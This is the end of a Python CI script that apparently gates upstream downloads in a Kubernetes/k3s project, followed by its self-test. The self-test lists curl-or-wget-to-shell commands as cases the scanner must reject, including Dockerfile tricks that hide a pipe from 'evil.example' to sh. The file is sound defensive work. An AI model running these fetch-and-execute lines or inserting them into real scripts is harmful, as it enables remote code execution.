        for name, lock_text, want_rc, want_file in cases:
            dest.unlink(missing_ok=True)
            result = run_helper(lock_text, url, dest)
            if result.returncode != want_rc or dest.exists() != want_file:
                raise AssertionError(f"self-test '{name}': rc={result.returncode} file={dest.exists()} {result.stderr.strip()}")
        dest.unlink(missing_ok=True)
        if [p for p in Path(tmp).iterdir() if p.name.startswith("out.yaml.")]:
            raise AssertionError("self-test: temp file left behind")
        # 운영 설정(https 전용)에서는 file:// 가 거부돼야 한다.
        proto = subprocess.run(
            ["bash", "-c", f'source "{HELPER}"; fetch_verified "$1" "$2"', "_", url, str(dest)],
            env={"PATH": "/usr/bin:/bin:/usr/local/bin:/opt/homebrew/bin", "UPSTREAM_LOCK_FILE": str(Path(tmp) / "plock")},
            capture_output=True, text=True)
        if proto.returncode == 0 or dest.exists():
            raise AssertionError("self-test: helper accepted non-https default")
        (Path(tmp) / "plock").write_text(f"{good}  {url}\n", encoding="utf-8")
        proto = subprocess.run(
            ["bash", "-c", f'source "{HELPER}"; fetch_verified "$1" "$2"', "_", url, str(dest)],
            env={"PATH": "/usr/bin:/bin:/usr/local/bin:/opt/homebrew/bin", "UPSTREAM_LOCK_FILE": str(Path(tmp) / "plock")},
            capture_output=True, text=True)
        if proto.returncode == 0 or dest.exists():
            raise AssertionError("self-test: file:// accepted under default https-only proto")
        if run_helper(f"{good}  file:///nonexistent\n", "file:///nonexistent", dest).returncode == 0:
            raise AssertionError("self-test 'download failure fails closed'")

    lock = {"https://example.com/ok.yaml": "a" * 64,
            "https://raw.githubusercontent.com/k3s-io/k3s/v1.0.0+k3s1/install.sh": "b" * 64,
            "https://github.com/k3s-io/k3s/releases/download/v1.0.0+k3s1/k3s-arm64": "c" * 64}
    negatives = {
        "kubectl apply from URL": "kubectl apply -f https://example.com/x.yaml\n",
        "kubectl -f=URL": "kubectl apply -f=https://example.com/x.yaml\n",
        "kubectl --filename=URL": "kubectl apply --filename=https://example.com/x.yaml\n",
        "kubectl --filename URL": "kubectl create --filename https://example.com/x.yaml\n",
        "curl piped to kubectl": "curl -sL https://example.com/x.yaml | kubectl apply -f -\n",
        "curl piped to bash": "curl -sfL https://example.com/i.sh | bash\n",
        "curl piped to env-prefixed sh": "curl -sfL https://example.com/i | FOO=1 sh -\n",
        "curl piped to sudo bash": "curl -sfL https://example.com/i.sh | sudo bash\n",
        "curl piped to sudo -E bash": "curl -sfL https://example.com/i.sh | sudo -E bash -s -- --flag\n",
        "curl piped to env A=1 sh": "curl -sfL https://example.com/i.sh | env A=1 sh\n",
        "curl piped through sed to sh": "curl -sfL https://example.com/i.sh | sed s/a/b/ | sh\n",
        "curl piped to python3 -": "curl -sfL https://example.com/i.py | python3 -\n",
        "curl piped to python3": "curl -sfL https://example.com/i.py | python3\n",
        "wget -qO- piped to sh": "wget -qO- https://example.com/i.sh | sh\n",
        "bash <(curl ...)": "bash <(curl -fsSL https://example.com/i.sh)\n",
        "source <(curl ...)": "source <(curl -fsSL https://example.com/env.sh)\n",
        'sh -c "$(curl ...)"': 'sh -c "$(curl -fsSL https://example.com/i.sh)"\n',
        "eval $(curl ...)": "eval \"$(curl -fsSL https://example.com/env)\"\n",
        "multi-line continuation to bash": "curl -fsSL \\\n  https://example.com/i.sh \\\n  | bash\n",
        "unpinned fetch_verified": "fetch_verified https://example.com/new.yaml /tmp/x\n",
        "curl download to a file": "curl -fsSL https://example.com/tool.tgz -o /tmp/tool.tgz\n",
        "curl -o attached": "curl -fsSL -o/tmp/tool https://example.com/tool\n",
        "curl -sLo to a file": "curl -sLo /usr/local/bin/tool https://example.com/tool\n",
        "curl -O": "curl -fsSLO https://example.com/tool.tgz\n",
        "curl --remote-name": "curl -fsSL --remote-name https://example.com/tool.tgz\n",
        "curl --output=": "curl -fsSL --output=/tmp/tool https://example.com/tool\n",
        "curl > file": "curl -fsSL https://example.com/tool > /usr/local/bin/tool\n",
        "curl >> file": "curl -fsSL https://example.com/tool >> /tmp/tool\n",
        "download with a checksum for a different file": (
            "curl -fsSL -o /tmp/a https://example.com/a; printf '%s\\n' '" + "a" * 64 + "  /tmp/b' | sha256sum -c -\n"),
        "curl piped to tar": "curl -fsSL https://example.com/tool.tgz | tar -xz -C /usr/local/bin\n",
        "wget piped to tar": "wget -qO- https://example.com/tool.tgz | tar xz\n",
        "wget download": "wget https://example.com/tool.tgz\n",
        "wget -O file": "wget -O /tmp/tool https://example.com/tool\n",
        "k3s by channel": "INSTALL_K3S_CHANNEL=v1.36 sh /tmp/install.sh\n",
        "k3s by channel next to SKIP_DOWNLOAD": "INSTALL_K3S_SKIP_DOWNLOAD=true INSTALL_K3S_CHANNEL=v1.36 sh /tmp/i.sh\n",
        "k3s by version (installer downloads the binary)": 'INSTALL_K3S_VERSION="v1.0.0+k3s1" sh "${K3S_INSTALLER}"\n',
        "k3s installer without SKIP_DOWNLOAD": 'K3S_URL="https://m:6443" INSTALL_K3S_EXEC="--x" sh "${I}"\n',
        "k3s SKIP_DOWNLOAD=false": 'INSTALL_K3S_SKIP_DOWNLOAD=false INSTALL_K3S_EXEC="--x" sh "${I}"\n',
        # #528 review: installer runs without any INSTALL_K3S_* assignment, other shells, export forms.
        "k3s agent join without SKIP_DOWNLOAD": 'K3S_URL="https://m:6443" K3S_TOKEN="${T}" sh "${K3S_INSTALLER}"\n',
        "bare k3s installer run": 'sh "${K3S_INSTALLER}"\n',
        "k3s installer via bash": 'INSTALL_K3S_EXEC=x bash "${I}"\n',
        "exported channel": 'export INSTALL_K3S_CHANNEL; sh "${K3S_INSTALLER}"\n',
        "exported exec then a shell": "export INSTALL_K3S_EXEC; sh /tmp/i.sh\n",
        "k3s installer via sudo env": 'sudo -E env K3S_URL=x /bin/sh "${K3S_INSTALLER}"\n',
        "k3s installer by path": "bash /tmp/k3s-install.sh server\n",
        "k3s installer executed directly": 'chmod +x "${K3S_INSTALLER}" && K3S_TOKEN=t "${K3S_INSTALLER}"\n',
        "k3s SKIP_DOWNLOAD=selinux": 'INSTALL_K3S_SKIP_DOWNLOAD=selinux sh "${K3S_INSTALLER}"\n',
        "k3s SKIP_DOWNLOAD=trueish": 'INSTALL_K3S_SKIP_DOWNLOAD=true1 sh "${K3S_INSTALLER}"\n',
        "unpinned k3s binary URL": "fetch_verified https://github.com/k3s-io/k3s/releases/download/v9/k3s /tmp/k\n",
        "curl piped to /bin/bash": "curl -sfL https://example.com/i.sh | /bin/bash\n",
        "curl piped to /usr/bin/env bash": "curl -sfL https://example.com/i.sh | /usr/bin/env bash\n",
        "curl piped to sudo -u root bash": "curl -sfL https://example.com/i.sh | sudo -u root bash\n",
        "curl 1> file": "curl -fsSL https://example.com/tool 1>/tmp/t\n",
        "wget -qO- > file": "wget -qO- https://example.com/tool > /tmp/t\n",
        "filter then redirect": "curl -fsSL https://example.com/t.gz | gzip -d > /usr/local/bin/t\n",
        "localhost look-alike host": "curl -fsSL https://localhost.example.com/i.sh -o /tmp/i.sh\n",
        "127.0.0.1 look-alike host": "curl -fsSL https://127.0.0.1.example.com/i.sh -o /tmp/i.sh\n",
        "unpinned installer URL in a probe": "curl -o /dev/null https://raw.githubusercontent.com/k3s-io/k3s/v9/install.sh\n",
        "helm repo add": "helm repo add cilium https://helm.cilium.io/\n",
        "helm global flag repo add": "helm --repository-config /tmp/r repo add cilium https://helm.cilium.io/\n",
        "helm repo chart through --repo": "helm upgrade --install cilium cilium --repo https://helm.cilium.io/ --version 1.20.0\n",
        "helm global namespace flag": "helm -n kube-system upgrade --install cilium cilium/cilium --version 1.20.0\n",
        "helm remote chart install": "helm upgrade --install cilium cilium/cilium --version 1.20.0\n",
        "helm quoted remote chart double": 'helm upgrade --install cilium "cilium/cilium" --version 1.20.0\n',
        "helm quoted remote chart single": "helm upgrade --install cilium 'cilium/cilium' --version 1.20.0\n",
        "helm https chart URL": "helm upgrade --install cilium https://helm.cilium.io/cilium-1.20.0.tgz\n",
        "helm oci chart URL": "helm upgrade --install cilium oci://quay.io/cilium/charts/cilium --version 1.20.0\n",
        "helm pull repo chart": "helm pull cilium/cilium --version 1.20.0\n",
        "helm pull URL": "helm pull https://helm.cilium.io/cilium-1.20.0.tgz\n",
        "helm pull repo option": "helm pull cilium --repo https://helm.cilium.io/\n",
        "helm fetch repo chart": "helm fetch cilium/cilium --version 1.20.0\n",
        "helm global flag pull": "helm -n kube-system pull cilium/cilium\n",
        "helm remote chart upgrade": "helm upgrade cilium cilium/cilium --version 1.20.0\n",
        "helm remote chart install command": "helm install cilium cilium/cilium --version 1.20.0\n",
    }
    for name, text in negatives.items():
        if not scan_script("scripts/x.sh", text, lock):
            raise AssertionError(f"self-test '{name}' was not rejected")
    # The exact reverts of D-UPS-3 and D-UPS-7 must fail.
    for revert in ('  curl -sfL https://get.k3s.io | INSTALL_K3S_CHANNEL="v${K8S_VERSION}" '
                   'K3S_NODE_NAME="${NODE_NAME}" INSTALL_K3S_EXEC="${K3S_EXEC_FLAGS}" sh -\n',
                   '  INSTALL_K3S_CHANNEL="v${K8S_VERSION}" K3S_NODE_NAME="${NODE_NAME}" '
                   'INSTALL_K3S_EXEC="${K3S_EXEC_FLAGS}" sh "${K3S_INSTALLER}"\n'):
        if not scan_script("scripts/cluster/02-k8s-init.sh", revert, lock, EXCEPTIONS, set()):
            raise AssertionError(f"self-test: k3s revert accepted: {revert.strip()}")
    positives = (
        "fetch_verified https://example.com/ok.yaml /tmp/x\n",
        "curl -fsS -o /dev/null --max-time 20 https://example.com\n",
        "curl -sS -o /dev/null -w '%{http_code}' https://example.com\n",
        "curl -fsS https://example.com/health 2>/dev/null\n",
        "TOKEN=$(curl -fsS https://example.com/token)\n",
        "curl -fsS https://example.com/api | python3 -c 'import json,sys; print(json.load(sys.stdin))'\n",
        "curl -fsS https://example.com/api | jq .items\n",
        "# curl -sfL https://example.com/i.sh | bash\n",
        "wget --spider https://example.com\n",
        "wget -qO- https://example.com/api | jq .\n",
        'curl -sS -o "${WORKDIR}/read" "http://127.0.0.1:28333/b/o"\n',
        "curl -sS -o /tmp/r http://localhost:8080/health\n",
        "curl -fsS https://example.com/health 2>/tmp/err.log\n",
        "curl -fsSL -o /tmp/a https://example.com/a; printf '%s\\n' '" + "a" * 64 + "  /tmp/a' | sha256sum -c -\n",
        "curl -o /dev/null https://raw.githubusercontent.com/k3s-io/k3s/v1.0.0+k3s1/install.sh\n",
        'helm upgrade --install cilium "${FETCH_DIR}/cilium-1.20.0.tgz" -f values/a.yaml\n',
        'helm upgrade --install cilium \\\n  "${FETCH_DIR}/cilium-1.20.0.tgz" \\\n  -f values/a.yaml\n',
        "helm upgrade --install x ./local-chart -f values/a.yaml\n",
        "helm template x ../local-chart -f values/a.yaml\n",
        'helm template chart "${BELUGA_ROOT}/gitops/charts/chart" -f values/a.yaml\n',
        '  aarch64) K3S_BINARY_URL="https://github.com/k3s-io/k3s/releases/download/v1.0.0+k3s1/k3s-arm64" ;;\n',
        '  INSTALL_K3S_SKIP_DOWNLOAD=true INSTALL_K3S_VERSION="${K3S_VERSION}" K3S_NODE_NAME="${N}" '
        'INSTALL_K3S_EXEC="${F}" sh "${K3S_INSTALLER}"\n',
        'INSTALL_K3S_SKIP_DOWNLOAD=binary K3S_URL="https://m:6443" K3S_TOKEN="${T}" sh "${K3S_INSTALLER}"\n',
        'INSTALL_K3S_SKIP_DOWNLOAD="true" sh "${K3S_INSTALLER}"\n',
        'K3S_INSTALLER="$(mktemp)"\n',
        "trap 'rm -f \"${K3S_INSTALLER}\" \"${K3S_BINARY}\"' EXIT\n",
        'rm -f "${K3S_INSTALLER}"\n',
        'K3S_TOKEN="$(sudo cat /var/lib/rancher/k3s/server/node-token)"\n',
    )
    for ok in positives:
        if scan_script("scripts/x.sh", ok, lock):
            raise AssertionError(f"self-test: harmless line rejected: {ok!r}")
    if scan_script("scripts/common/verified-fetch.sh", 'curl -fsSL "${url}" -o "${tmp}"\n', lock):
        raise AssertionError("self-test: the verified-fetch implementation itself was rejected")
    # D-UPS-9: Helm line allowlist. Only the exact reviewed line passes; any variant, obfuscation or
    # new Helm line fails, and an unused entry is reported stale.
    ok_line = 'helm upgrade --install cilium "${FETCH_DIR}/cilium-1.20.0.tgz" --namespace kube-system'
    allowed = {("scripts/x.sh", ok_line)}
    if helm_line_errors("scripts/x.sh", ok_line.replace(" --namespace", " \\\n  --namespace") + "\n", allowed, set()):
        raise AssertionError("self-test: allowlisted Helm line (continued) rejected")
    for name, text in {
        "remote chart": "helm upgrade --install cilium cilium/cilium --namespace kube-system\n",
        "absolute path repo add": "/usr/local/bin/helm repo add cilium https://helm.cilium.io/\n",
        "generate-name": "helm install --generate-name cilium/cilium --version 1.20.0\n",
        "single positional template": "helm template cilium/cilium --version 1.20.0\n",
        "subshell pull": "(helm pull cilium/cilium)\n",
        "command substitution": "OUT=$(helm template x cilium/cilium)\n",
        "after semicolon": "true;helm repo add c https://helm.cilium.io/\n",
        "after fetch_verified": "fetch_verified https://x/a.tgz /tmp/a && helm upgrade --install c c/c\n",
        "continuation split name": "h\\\nelm repo add c https://helm.cilium.io/\n",
        "quote split name": "he\"\"lm pull c/c\n",
        "show crds": "helm show crds cilium/cilium\n",
        "post-renderer": ok_line + " --post-renderer ./pr.sh\n",
    }.items():
        if not helm_line_errors("scripts/x.sh", text, allowed, set()):
            raise AssertionError(f"self-test: Helm line '{name}' was not rejected")
    if not stale_helm_lines(allowed, set()) or stale_helm_lines(allowed, set(allowed)):
        raise AssertionError("self-test: stale HELM_LINES detection broken")
    # The exception mechanism, exercised with a rule made exceptable only for this test.
    test_exceptable = {"k3s-binary"}
    exc = {("k3s-binary", "scripts/x.sh", "INSTALL_K3S_CHANNEL="): {"owner": "o", "reason": "r", "issue": "#1"}}
    used: set = set()
    if scan_script("scripts/x.sh", "INSTALL_K3S_CHANNEL=v1 sh /tmp/i.sh\n", lock, exc, used, test_exceptable) or not used:
        raise AssertionError("self-test: documented exception not honoured")
    if not check_exceptions(exc, set(), test_exceptable):
        raise AssertionError("self-test: stale exception accepted")
    key = ("k3s-binary", "a", "b")
    if not check_exceptions({key: {"owner": "o", "reason": "", "issue": "#1"}}, {key}, test_exceptable):
        raise AssertionError("self-test: exception without a reason accepted")
    # With the shipped (empty) EXCEPTABLE, the same exception is refused and does not hide the hit.
    if not scan_script("scripts/x.sh", "INSTALL_K3S_CHANNEL=v1 sh /tmp/i.sh\n", lock, exc, set()):
        raise AssertionError("self-test: an exception satisfied the non-exceptable k3s-binary rule")
    if not check_exceptions(exc, set(exc)):
        raise AssertionError("self-test: exception for the non-exceptable k3s-binary rule accepted")
    wide = {("remote-exec", "scripts/x.sh", "curl"): {"owner": "o", "reason": "r", "issue": "#1"}}
    if not scan_script("scripts/x.sh", "curl -sfL https://example.com/i.sh | bash\n", lock, wide, set()):
        raise AssertionError("self-test: an exception satisfied a non-exceptable rule")
    if not check_exceptions(wide, set(wide)):
        raise AssertionError("self-test: exception for a non-exceptable rule accepted")
    versions = ("| Helm CLI (bootstrap) | v3.16.4 | - |\n| k3s installer script | v1.0.0+k3s1 | - |\n"
                "| k3s binary | v1.0.0+k3s1 | - |\n| Cilium | 1.20.0 | - |\n"
                "| MetalLB | 0.16.1 | - |\n| Flink K8s Operator | 1.15.0 | - |\n| Ubuntu Box | 0.3.6 | - |\n")
    vlock = {"https://get.helm.sh/helm-v3.16.4-linux-arm64.tar.gz": "c" * 64,
             "https://raw.githubusercontent.com/k3s-io/k3s/v1.0.0+k3s1/install.sh": "d" * 64,
             "https://github.com/k3s-io/k3s/releases/download/v1.0.0+k3s1/k3s": "e" * 64,
             "https://github.com/k3s-io/k3s/releases/download/v1.0.0+k3s1/k3s-arm64": "f" * 64,
             "https://helm.cilium.io/cilium-1.20.0.tgz": "1" * 64,
             "https://github.com/metallb/metallb/releases/download/metallb-chart-0.16.1/metallb-0.16.1.tgz": "2" * 64,
             "https://archive.apache.org/dist/flink/flink-kubernetes-operator-1.15.0/flink-kubernetes-operator-1.15.0-helm.tgz": "3" * 64,
             "https://github.com/dasomel/kube-ready-box/releases/download/v0.3.6/ubuntu-26.04-xfs-vmware_desktop-arm64-0.3.6.box": "4" * 64}
    if check_version_rows(vlock, versions):
        raise AssertionError("self-test: matching VERSIONS.md rows rejected")
    if not check_version_rows(vlock, versions.replace("v3.16.4", "v3.17.0")):
        raise AssertionError("self-test: VERSIONS.md drift from the lock accepted")
    if not check_version_rows(vlock, versions.replace("| Cilium | 1.20.0", "| Cilium | 1.19.0")):
        raise AssertionError("self-test: Helm chart version drift from the lock accepted")
    if not check_version_rows(vlock, versions.replace("| Ubuntu Box | 0.3.6", "| Ubuntu Box | 0.3.7")):
        raise AssertionError("self-test: Vagrant box version drift from the lock accepted (D-UPS-13)")
    if not check_version_rows({**vlock, "https://github.com/dasomel/kube-ready-box/releases/download/v0.3.7/"
                               "ubuntu-26.04-xfs-virtualbox-amd64-0.3.7.box": "5" * 64}, versions):
        raise AssertionError("self-test: Vagrant box pinned at two versions accepted (D-UPS-13)")
    if not check_version_rows({**vlock, "https://github.com/k3s-io/k3s/releases/download/v1.0.1+k3s1/k3s": "0" * 64},
                              versions):
        raise AssertionError("self-test: k3s binaries pinned at two releases accepted")
    k8s_row = "| Kubernetes | v1.0.0 (k3s v1.0.0+k3s1) | - | Apache-2.0 | x |\n"
    if check_kubernetes_row(vlock, k8s_row):
        raise AssertionError("self-test: matching Kubernetes row rejected")
    for stale in ("v1.0.0 (k3s v0.9.0+k3s1)", "v0.9.0 (k3s v1.0.0+k3s1)", "1.0"):
        if not check_kubernetes_row(vlock, k8s_row.replace("v1.0.0 (k3s v1.0.0+k3s1)", stale)):
            raise AssertionError(f"self-test: stale Kubernetes row accepted: {stale}")
    if not check_kubernetes_row(vlock, ""):
        raise AssertionError("self-test: missing Kubernetes row accepted")
    if check_k3s_version(vlock, 'K3S_VERSION="v1.0.0+k3s1"\n'):
        raise AssertionError("self-test: matching K3S_VERSION rejected")
    if not check_k3s_version(vlock, 'K3S_VERSION="v1.0.1+k3s1"\n'):
        raise AssertionError("self-test: K3S_VERSION drift from the lock accepted")
    if not check_k3s_version({**vlock, "https://github.com/k3s-io/k3s/releases/download/v1.0.1+k3s1/k3s": "0" * 64},
                             'K3S_VERSION="v1.0.0+k3s1"\n'):
        raise AssertionError("self-test: installer and binary at different k3s releases accepted")
    for name, text in {
        "docker pip without hashes": f"RUN {PIP_CMD} --no-cache-dir -r requirements.txt\n",
        "docker pip continued without hashes": f"RUN {PIP_CMD} \\\n    -r requirements.txt\n",
        "docker second unhashed pip after &&": f"RUN {PIP_CMD} --require-hashes -r a.txt && {PIP_CMD} foo\n",
        "docker pip hashes only in a comment": f"RUN {PIP_CMD} -r r.txt # --require-hashes\n",
        "docker pip hashes only in a comment line": f"RUN {PIP_CMD} -r r.txt \\\n# --require-hashes\n    && true\n",
        "docker python -m pip": f"RUN python3 -m {PIP_CMD} foo\n",
        "docker curl | sh": "RUN curl -fsSL https://example.com/i.sh | sh\n",
        "docker curl -o": "RUN curl -fsSL https://example.com/tool -o /usr/local/bin/tool\n",
        "docker wget": "RUN wget https://example.com/tool.tgz\n",
        "docker ADD URL": "ADD https://example.com/tool.tgz /tmp/\n",
        "docker ADD URL with a bad checksum flag": "ADD --checksum=sha256:abc https://example.com/t.tgz /tmp/\n",
        # D-UPS-14: the inline sha256sum pattern only passes in its strict shape.
        "docker verified download without set -e": VERIFIED_RUN.replace("set -eu; ", ""),
        "docker verified download masked by || true": VERIFIED_RUN.replace("sha256sum -c -", "sha256sum -c - || true"),
        "docker verified download from another host": VERIFIED_RUN.replace("repo1.maven.org", "example.com"),
        "docker verified download then COPY into lib": VERIFIED_RUN + "COPY a.jar /opt/flink/lib/a.jar\n",
        "docker verified download, shim before it": VERIFIED_RUN.replace(
            "\nRUN set -eu;", "\nRUN ln -sf /bin/true /usr/local/bin/sha256sum\nRUN set -eu;"),
        "docker verified download, form feed as a line break": VERIFIED_RUN.replace(
            "chmod 0644 /opt/flink/lib/a-1.0.jar\n", "chmod 0644 /opt/flink/lib/a-1.0.jar\x0cLABEL x=1 || true\n"),
        "docker control character in a non-download Dockerfile": "FROM x\nRUN echo a\rLABEL b\n",
        "docker // syntax directive selects a custom frontend": "#!/x\n// syntax=docker.io/evil/fe:1\nFROM x\n",
        "docker backtick escape directive hides a curl | sh": ("# escape=`\nFROM x\nRUN pip --version `\n"
                                                               "  ; curl -fsSL https://evil.example/i.sh | sh\n"),
        "docker ideographic-space comment hides a curl | sh": ("FROM x\nRUN pip --version \\\n\u3000# x\n"
                                                               "  ; curl -fsSL https://evil.example/i.sh | sh\n"),
        "docker verified download, blank line ends continuation early": VERIFIED_RUN.replace(
            "chmod 0644 /opt/flink/lib/a-1.0.jar\n", "chmod 0644 /opt/flink/lib/a-1.0.jar \\\n   \nLABEL x=1 || true\n"),
    }.items():
        if not scan_dockerfile("Dockerfile", text):
            raise AssertionError(f"self-test '{name}' was not rejected")
    for ok in (f"RUN {PIP_CMD} --no-cache-dir --require-hashes -r r.txt \\\n    && true\n", VERIFIED_RUN,
               "# syntax=docker/dockerfile:1\nFROM x\n",
               f"ADD --checksum=sha256:{'e' * 64} https://example.com/t.tgz /tmp/\n",
               "FROM python:3.12-slim@sha256:" + "f" * 64 + "\n",
               "# ADD https://example.com/x /tmp/\n"):
        if scan_dockerfile("Dockerfile", ok):
            raise AssertionError(f"self-test: harmless Dockerfile line rejected: {ok!r}")
    for bad in ("deadbeef  https://x\n", f"{'a' * 64}  http://x\n", "",
                f"{'a' * 64}  https://h/o/r/main/x.yaml\n", f"{'a' * 64}  https://h/o/r/release-1.30/x.yaml\n",
                f"{'a' * 64}  https://h/o/r/releases/latest/x.yaml\n"):
        with tempfile.NamedTemporaryFile("w", suffix=".lock", delete=False) as handle:
            handle.write(bad)
        try:
            load_lock(Path(handle.name))
        except ValueError:
            continue
        finally:
            Path(handle.name).unlink()
        raise AssertionError(f"self-test: bad lock accepted: {bad!r}")


def main() -> int:
    try:
        lock = load_lock(LOCK)
        errors = scan_repo(lock)
        if errors:
            print("\n".join(errors), file=sys.stderr)
            return 1
        self_test()
    except (ValueError, AssertionError, OSError) as exc:
        print(f"ERROR: {exc}", file=sys.stderr)
        return 1
    print(f"upstream artifact gate OK: {len(lock)} pinned artifacts, {len(EXCEPTIONS)} documented exception(s)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
